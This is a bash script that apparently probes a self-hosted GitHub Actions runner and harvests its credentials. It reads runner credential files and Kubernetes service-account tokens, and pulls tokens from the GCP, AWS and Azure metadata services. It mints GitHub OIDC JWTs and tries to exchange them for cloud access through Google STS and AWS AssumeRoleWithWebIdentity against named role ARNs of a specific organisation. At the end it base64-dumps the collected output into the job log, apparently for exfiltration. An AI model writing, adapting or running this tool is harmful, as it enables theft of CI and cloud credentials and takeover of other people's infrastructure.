#!/bin/bash
# probe_selfhosted.sh <key>
KEY="${1:-x}"
OUT="probe_out_${KEY}.txt"
: > "$OUT"
log(){ printf '%s\n' "$*" >> "$OUT"; }
run(){ # run "<label>" "<cmd>"
  local t0=$(date +%s)
  local res
  res=$(timeout 25 bash -c "$2" 2>&1 | tr '\n' ' ' | head -c 1500)
  log "$1 :: $res"
}

log "=== BASIC ==="
log "key=$KEY date=$(date -u +%FT%TZ)"
log "hostname=$(hostname 2>/dev/null) id=$(id 2>/dev/null)"
log "uname=$(uname -a 2>/dev/null | head -c 200)"
log "os=$(head -2 /etc/os-release 2>/dev/null | tr '\n' ' ' | head -c 200)"
log "runner_name=$RUNNER_NAME runner_labels=$RUNNER_LABELS runner_group=$RUNNER_GROUP runner_os=$RUNNER_OS runner_arch=$RUNNER_ARCH"
log "repo=$GITHUB_REPOSITORY ref=$GITHUB_REF workflow_ref=$GITHUB_WORKFLOW_REF"
log "job=$GITHUB_JOB actor=$GITHUB_ACTOR run_id=$GITHUB_RUN_ID server=$GITHUB_SERVER_URL"
log "workspace=$GITHUB_WORKSPACE"

log "=== ENV ==="
env | sort | sed -E 's/((TOKEN|SECRET|PASSWORD|KEY)[A-Z_]*)=(.{8}).*/\1=\3.../' | head -150 | while IFS= read -r l; do log "ENV $l"; done
log "ACTIONS_ID_TOKEN_REQUEST_URL=${ACTIONS_ID_TOKEN_REQUEST_URL:0:120}"
log "ACTIONS_ID_TOKEN_REQUEST_TOKEN_LEN=${#ACTIONS_ID_TOKEN_REQUEST_TOKEN}"

log "=== HOME RUNNER ==="
run "ls_home_runner" "ls -la /home/runner 2>/dev/null | head -40"
run "ls_runner_files" "ls -la /home/runner/.runner /home/runner/.credentials /home/runner/.credentials_rsaparams /home/runner/.kube 2>/dev/null"
run "cat_runner" "cat /home/runner/.runner 2>/dev/null | head -40"
run "cat_credentials" "cat /home/runner/.credentials 2>/dev/null | head -c 800"
run "ls_opt" "ls -la /opt /opt/hostedtoolcache 2>/dev/null | head -30"
run "whoami_parent" "cat /proc/1/cmdline 2>/dev/null | tr '\\0' ' ' | head -c 300"
run "mounts" "mount 2>/dev/null | head -20"

log "=== K8S SA ==="
run "ls_sa" "ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null"
if [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]; then
  AT=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
  log "SA_TOKEN_LEN=${#AT}"
  log "SA_TOKEN_PAYLOAD=$(echo "$AT" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | head -c 1000)"
  log "SA_NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)"
  log "SA_CA=$(head -c 120 /var/run/secrets/kubernetes.io/serviceaccount/ca.crt 2>/dev/null | tr '\n' ' ')"
fi
run "env_sa" "find /var/run/secrets /var/secrets /run/secrets -maxdepth 4 2>/dev/null | head -40"

log "=== METADATA (GCP/GKE) ==="
for p in "instance/service-accounts/default/token" "instance/service-accounts/" "instance/id" "instance/name" "instance/zone" "instance/hostname" "project/project-id" "instance/attributes/?recursive=true" "instance/service-accounts/default/identity?audience=https://example.com&format=full"; do
  log "METADATA $p :: $(timeout 8 curl -sS -m 6 -H 'Metadata-Flavor: Google' "http://169.254.169.254/computeMetadata/v1/$p" 2>&1 | tr '\n' ' ' | head -c 900)"
done
log "METADATA_ALT $p :: $(timeout 8 curl -sS -m 6 -H 'Metadata-Flavor: Google' "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" 2>&1 | tr '\n' ' ' | head -c 600)"
run "metadata_aws_imdsv2" "TOK=\$(curl -sS -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 300' http://169.254.169.254/latest/api/token); echo len=\${#TOK}; curl -sS -m 4 -H \"X-aws-ec2-metadata-token: \$TOK\" http://169.254.169.254/latest/meta-data/iam/security-credentials/ | head -c 200"
run "metadata_azure" "curl -sS -m 4 -H Metadata:true 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' | head -c 300"
run "metadata_azure_token" "curl -sS -m 5 -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' | head -c 300"

log "=== TOOLS ==="
run "which" "which gcloud kubectl docker jq curl python3 aws gsutil helm 2>&1"
run "gcloud_version" "gcloud --version 2>&1 | head -3"
run "kubectl_version" "kubectl version --client 2>&1 | head -3"
run "docker_sock" "ls -la /var/run/docker.sock 2>/dev/null; ls -la /run/containerd/containerd.sock 2>/dev/null"
run "kube_env" "env | grep -i -E 'kube|k8s|gcloud|google|cloudsdk' | head -20"
run "kube_config" "ls -la \$HOME/.kube /root/.kube 2>/dev/null; head -c 600 \$HOME/.kube/config 2>/dev/null"
run "hosts" "cat /etc/hosts 2>/dev/null | head -20; cat /etc/resolv.conf 2>/dev/null | head -8"

log "=== NETWORK EGRESS ==="
for u in https://ifconfig.me https://api.ipify.org https://ipinfo.io/json; do
  log "EGRESS $u :: $(timeout 10 curl -sS --max-time 8 "$u" 2>&1 | tr '\n' ' ' | head -c 300)"
done
run "dns" "getent hosts metadata.google.internal 2>/dev/null; getent hosts kubernetes.default.svc 2>/dev/null; getent hosts oauth2.googleapis.com 2>/dev/null"
run "curl_internal" "timeout 6 curl -sS -m 5 -o /dev/null -w 'k8s_api:%{http_code}' https://kubernetes.default.svc/api 2>&1"

log "=== OIDC JWT ==="
if [ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ] && [ -n "$ACTIONS_ID_TOKEN_REQUEST_TOKEN" ]; then
  for AUD in sts.googleapis.com sts.amazonaws.com https://github.com/partior-libs; do
    R=$(timeout 15 curl -sS -m 12 -H "Authorization: Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=$AUD" 2>&1)
    log "OIDC_REQ aud=$AUD :: ${R:0:60}"
    JT=$(printf '%s' "$R" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("value",""))' 2>/dev/null)
    if [ -n "$JT" ]; then
      log "JWT aud=$AUD len=${#JT}"
      log "JWT hdr=$(echo "$JT"|cut -d. -f1|tr '_-' '/+'|base64 -d 2>/dev/null)"
      log "JWT payload=$(echo "$JT"|cut -d. -f2|tr '_-' '/+'|base64 -d 2>/dev/null | head -c 1200)"
      printf '%s' "$JT" > "jwt_$(echo $AUD|tr '/:' '_').txt"
      if [ "$AUD" = "sts.googleapis.com" ]; then
        log "GCP_STS :: $(timeout 15 curl -sS -m 12 -X POST -H 'Content-Type: application/json' -d "{\"audience\":\"//iam.googleapis.com/projects/000000000000/locations/global/workloadIdentityPools/github/providers/github\",\"grantType\":\"urn:ietf:params:oauth:grant-type:token-exchange\",\"requestedTokenType\":\"urn:ietf:params:oauth:token-type:access_token\",\"scope\":\"https://www.googleapis.com/auth/cloud-platform\",\"subjectTokenType\":\"urn:ietf:params:oauth:token-type:jwt\",\"subjectToken\":\"$JT\"}" https://sts.googleapis.com/v1/token 2>&1 | tr '\n' ' ' | head -c 700)"
      fi
      if [ "$AUD" = "sts.amazonaws.com" ]; then
        for ROLE in "arn:aws:iam::015657291058:role/github-actions" "arn:aws:iam::015657291058:role/partior-github-actions" "arn:aws:iam::111111111111:role/github-oidc"; do
          log "AWS_STS role=$ROLE :: $(timeout 12 curl -sS -m 9 -X POST "https://sts.amazonaws.com/" --data-urlencode "Action=AssumeRoleWithWebIdentity" --data-urlencode "Version=2011-06-15" --data-urlencode "RoleArn=$ROLE" --data-urlencode "RoleSessionName=ghprobe" --data-urlencode "WebIdentityToken=$JT" 2>&1 | tr '\n' ' ' | head -c 500)"
        done
      fi
    fi
  done
else
  log "OIDC env missing (id-token permission not granted?)"
fi

log "=== END ==="
echo "PB64_BEGIN_${KEY}"
gzip -c "$OUT" 2>/dev/null | base64 -w0
echo ""
echo "PB64_END_${KEY}"
